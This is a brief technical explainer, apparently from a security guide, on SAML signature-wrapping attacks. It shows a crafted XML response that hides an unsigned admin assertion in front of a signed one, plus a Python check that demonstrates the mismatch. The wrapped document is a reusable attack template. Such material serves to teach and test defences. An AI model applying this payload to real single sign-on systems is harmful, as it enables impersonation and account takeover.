**A signed SAML assertion is only trustworthy when the element the application reads the `NameID` from is the element the signature reference points at by ID; a wrapped document contains a second, unsigned assertion for the code to pick up.**

```bash
cat > /tmp/saml.xml <<'XML'
<Response><Assertion ID="evil"><NameID>admin@target.example</NameID></Assertion>
<Assertion ID="orig"><NameID>attacker@evil.example</NameID><Signature><Reference URI="#orig"/></Signature></Assertion></Response>
XML
python3 -c "import xml.etree.ElementTree as E; r=E.parse('/tmp/saml.xml').getroot(); a=r.findall('Assertion'); print('assertions',len(a),[x.get('ID') for x in a],'signed',r.find('.//Reference').get('URI'))"
```

Confirmation: the output shows `assertions 2 ['evil', 'orig'] signed #orig`, which proves that selecting an assertion by position returns the unsigned `evil` element while the signature still verifies against `orig`.

Failure looks like a parser or handler reporting one assertion, or the element whose `ID` equals the signature `URI` not being the element the `NameID` is read from - that mismatch is the wrapping, and it means the identity the application authenticates was chosen by whoever built the document.
